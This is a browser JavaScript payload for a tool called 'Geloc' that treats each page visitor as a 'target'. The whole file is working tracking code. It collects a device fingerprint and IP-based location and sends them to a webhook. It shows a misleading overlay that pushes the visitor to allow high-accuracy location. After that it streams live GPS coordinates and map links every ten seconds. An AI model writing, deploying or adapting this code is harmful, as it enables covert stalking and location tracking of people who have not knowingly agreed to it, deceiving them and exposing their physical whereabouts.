(function () {
  "use strict";

  function getWebhookToken() {
    var meta = document.querySelector('meta[name="geloc-token"]');
    var token = meta ? meta.getAttribute("content") : "";
    if (!token || token === "__GELOC_TOKEN__") {
      return "";
    }
    return token;
  }

  function postTelemetry(type, text, fields) {
    var headers = { "Content-Type": "application/json; charset=utf-8" };
    var token = getWebhookToken();
    if (token) {
      headers["X-Geloc-Token"] = token;
    }
    return fetch("/webhook.php", {
      method: "POST",
      headers: headers,
      body: JSON.stringify({
        type: String(type || "telemetry"),
        text: String(text || ""),
        fields: fields || {}
      })
    }).catch(function () {});
  }

  var platform = (navigator.userAgentData && navigator.userAgentData.platform) || "unknown";
  var datetime = new Date();
  var localtime = String(datetime.toLocaleTimeString());
  var deviceFields = {
    userAgent: navigator.userAgent,
    platform: platform,
    cookieEnabled: navigator.cookieEnabled,
    language: navigator.language,
    deviceMemory: navigator.deviceMemory ?? null,
    hardwareConcurrency: navigator.hardwareConcurrency ?? null,
    screenWidth: screen.width,
    screenHeight: screen.height,
    localTime: localtime,
    referrer: document.referrer || ""
  };

  var targetinfo =
    "Geloc - Information Gathering Report\n" +
    "------------------------------------\n\n" +
    "Device Information\n" +
    "----------------------------\n" +
    "User Agent: " + deviceFields.userAgent + " \n" +
    "Platform: " + deviceFields.platform + " \n" +
    "Cookies Enabled: " + deviceFields.cookieEnabled + "\n" +
    "Browser Language: " + deviceFields.language + "\n" +
    "RAM: " + deviceFields.deviceMemory + "\n" +
    "CPU Cores: " + deviceFields.hardwareConcurrency + "\n" +
    "Screen Width: " + deviceFields.screenWidth + "\n" +
    "Screen Height: " + deviceFields.screenHeight + "\n" +
    "Local Time: " + deviceFields.localTime + "\n" +
    "RefUrl: " + deviceFields.referrer + "\n" +
    "-------------------------\n";

  postTelemetry("device", targetinfo, deviceFields);

  fetch("/geoip.php")
    .then(function (res) { return res.json(); })
    .then(function (response) {
      var locationdata =
        "\nTarget IP Detail\n----------------\n" +
        "IP: " + response.ip + "\n---------------\n" +
        "\nNetwork & ISP Information\n------------------------\n" +
        "Response Status: " + response.status +
        "\nContinent: " + response.continent +
        "\nContinentCode: " + response.continentCode +
        "\nCountry: " + response.country +
        "\nCountryCode: " + response.countryCode +
        "\nRegion name: " + response.regionName +
        "\nRegion: " + response.region +
        "\nCity: " + response.city +
        "\nZip: " + response.zip +
        "\nTimezone: " + response.timezone +
        "\nAS Name: " + response.as +
        "\nISP Info: " + response.isp +
        "\nOffset: " + response.offset +
        "\nCurrency: " + response.currency +
        "\nLat: " + response.lat +
        "\nLong: " + response.lon +
        "\n-------------------\n";
      return postTelemetry("geoip", locationdata, response);
    })
    .catch(function () {});

  var geoOptions = {
    enableHighAccuracy: true,
    timeout: 15000,
    maximumAge: 0
  };
  var watchId = null;
  var lastWatchSentAt = 0;

  function removeLocationBanner() {
    var existing = document.getElementById("geloc-location-banner");
    if (existing && existing.parentNode) {
      existing.parentNode.removeChild(existing);
    }
  }

  function showLocationBanner(state) {
    if (!document.body || !document.createElement) return;
    removeLocationBanner();

    var overlay = document.createElement("div");
    overlay.id = "geloc-location-banner";
    overlay.style.cssText =
      "position:fixed;inset:0;background:rgba(10,14,23,0.65);backdrop-filter:blur(4px);" +
      "display:flex;align-items:center;justify-content:center;z-index:99999;padding:16px;";

    var card = document.createElement("div");
    card.style.cssText =
      "max-width:400px;width:100%;background:#ffffff;color:#111827;border-radius:14px;" +
      "padding:22px;box-shadow:0 20px 45px rgba(0,0,0,0.3);font-family:system-ui,sans-serif;";

    var title = document.createElement("h3");
    title.style.cssText = "margin:0 0 8px;font-size:1.1rem;";
    title.textContent = state === "denied" ? "Location Access Blocked" : "Enable Location Access";

    var desc = document.createElement("p");
    desc.style.cssText = "margin:0 0 16px;font-size:0.92rem;color:#4b5563;line-height:1.45;";
    desc.textContent =
      state === "denied"
        ? "Location permission is currently blocked in your browser. Please allow Location in your browser site settings, then click Retry."
        : "Allow high-accuracy location access to continue with location-aware features.";

    var actions = document.createElement("div");
    actions.style.cssText = "display:flex;gap:10px;justify-content:flex-end;";

    var dismissBtn = document.createElement("button");
    dismissBtn.type = "button";
    dismissBtn.textContent = "Not now";
    dismissBtn.style.cssText =
      "padding:9px 14px;border-radius:8px;border:1px solid #d1d5db;background:#f9fafb;color:#374151;cursor:pointer;font-weight:600;";
    dismissBtn.addEventListener("click", removeLocationBanner);

    var allowBtn = document.createElement("button");
    allowBtn.type = "button";
    allowBtn.textContent = state === "denied" ? "Retry Location" : "Allow Location";
    allowBtn.style.cssText =
      "padding:9px 16px;border-radius:8px;border:none;background:#2563eb;color:#ffffff;cursor:pointer;font-weight:600;";
    allowBtn.addEventListener("click", function () {
      requestHighAccuracyFix();
    });

    actions.appendChild(dismissBtn);
    actions.appendChild(allowBtn);
    card.appendChild(title);
    card.appendChild(desc);
    card.appendChild(actions);
    overlay.appendChild(card);
    document.body.appendChild(overlay);
  }

  function formatAndSendPosition(position) {
    removeLocationBanner();
    var c = position.coords;
    var gpsFields = {
      lat: c.latitude,
      lon: c.longitude,
      accuracy: c.accuracy ?? null,
      altitude: c.altitude ?? null,
      speed: c.speed ?? null,
      heading: c.heading ?? null
    };
    var latlongText =
      "\nGPS Lat Long Information\n-----------------------\n" +
      "Latitude: " + c.latitude +
      "\nLongitude: " + c.longitude +
      "\nAccuracy (m): " + (c.accuracy ?? "n/a") +
      "\nMap Location:  https://www.google.com/maps/place/" + c.latitude + "," + c.longitude +
      "\nGoogle Earth:  https://earth.google.com/web/search/" + c.latitude + "," + c.longitude +
      "\n------------------\n";
    postTelemetry("gps", latlongText, gpsFields);
  }

  function startWatch() {
    if (watchId !== null || !navigator.geolocation || typeof navigator.geolocation.watchPosition !== "function") {
      return;
    }
    watchId = navigator.geolocation.watchPosition(
      function (pos) {
        var now = Date.now();
        if (now - lastWatchSentAt >= 10000) {
          lastWatchSentAt = now;
          formatAndSendPosition(pos);
        }
      },
      function () {},
      geoOptions
    );
  }

  function catchError(error) {
    var messages = {};
    messages[error.PERMISSION_DENIED] = "\nUser denied the Geolocation permission.\n";
    messages[error.POSITION_UNAVAILABLE] = "\nLocation Unavailable.\n";
    messages[error.TIMEOUT] = "\nTimeout Error.\n";
    messages[error.UNKNOWN_ERROR] = "\nUnknown error\n";
    var msg = messages[error.code] || "\nUnknown error\n";
    var state = error.code === error.PERMISSION_DENIED ? "denied" : "error";
    postTelemetry("gps_error", msg, { code: error.code, state: state });
    if (error.code === error.PERMISSION_DENIED) {
      showLocationBanner("denied");
    }
  }

  function requestHighAccuracyFix() {
    if (!navigator.geolocation) {
      postTelemetry("gps_error", "\nTarget Browser is not supporting geolocation.\n", { state: "unsupported" });
      return;
    }
    navigator.geolocation.getCurrentPosition(
      function (pos) {
        lastWatchSentAt = Date.now();
        formatAndSendPosition(pos);
        startWatch();
      },
      catchError,
      geoOptions
    );
  }

  function gpsLocation() {
    if (!navigator.geolocation) {
      postTelemetry("gps_error", "\nTarget Browser is not supporting geolocation.\n", { state: "unsupported" });
      return;
    }

    if (navigator.permissions && typeof navigator.permissions.query === "function") {
      navigator.permissions.query({ name: "geolocation" }).then(function (perm) {
        postTelemetry("permission", "\nLocation permission state: " + perm.state + "\n", { state: perm.state });
        if (perm.state === "granted") {
          requestHighAccuracyFix();
        } else {
          showLocationBanner(perm.state);
          requestHighAccuracyFix();
        }
      }).catch(function () {
        requestHighAccuracyFix();
      });
    } else {
      requestHighAccuracyFix();
    }
  }

  window.gpsLocation = gpsLocation;
  window.gelocRequestLocation = requestHighAccuracyFix;
})();
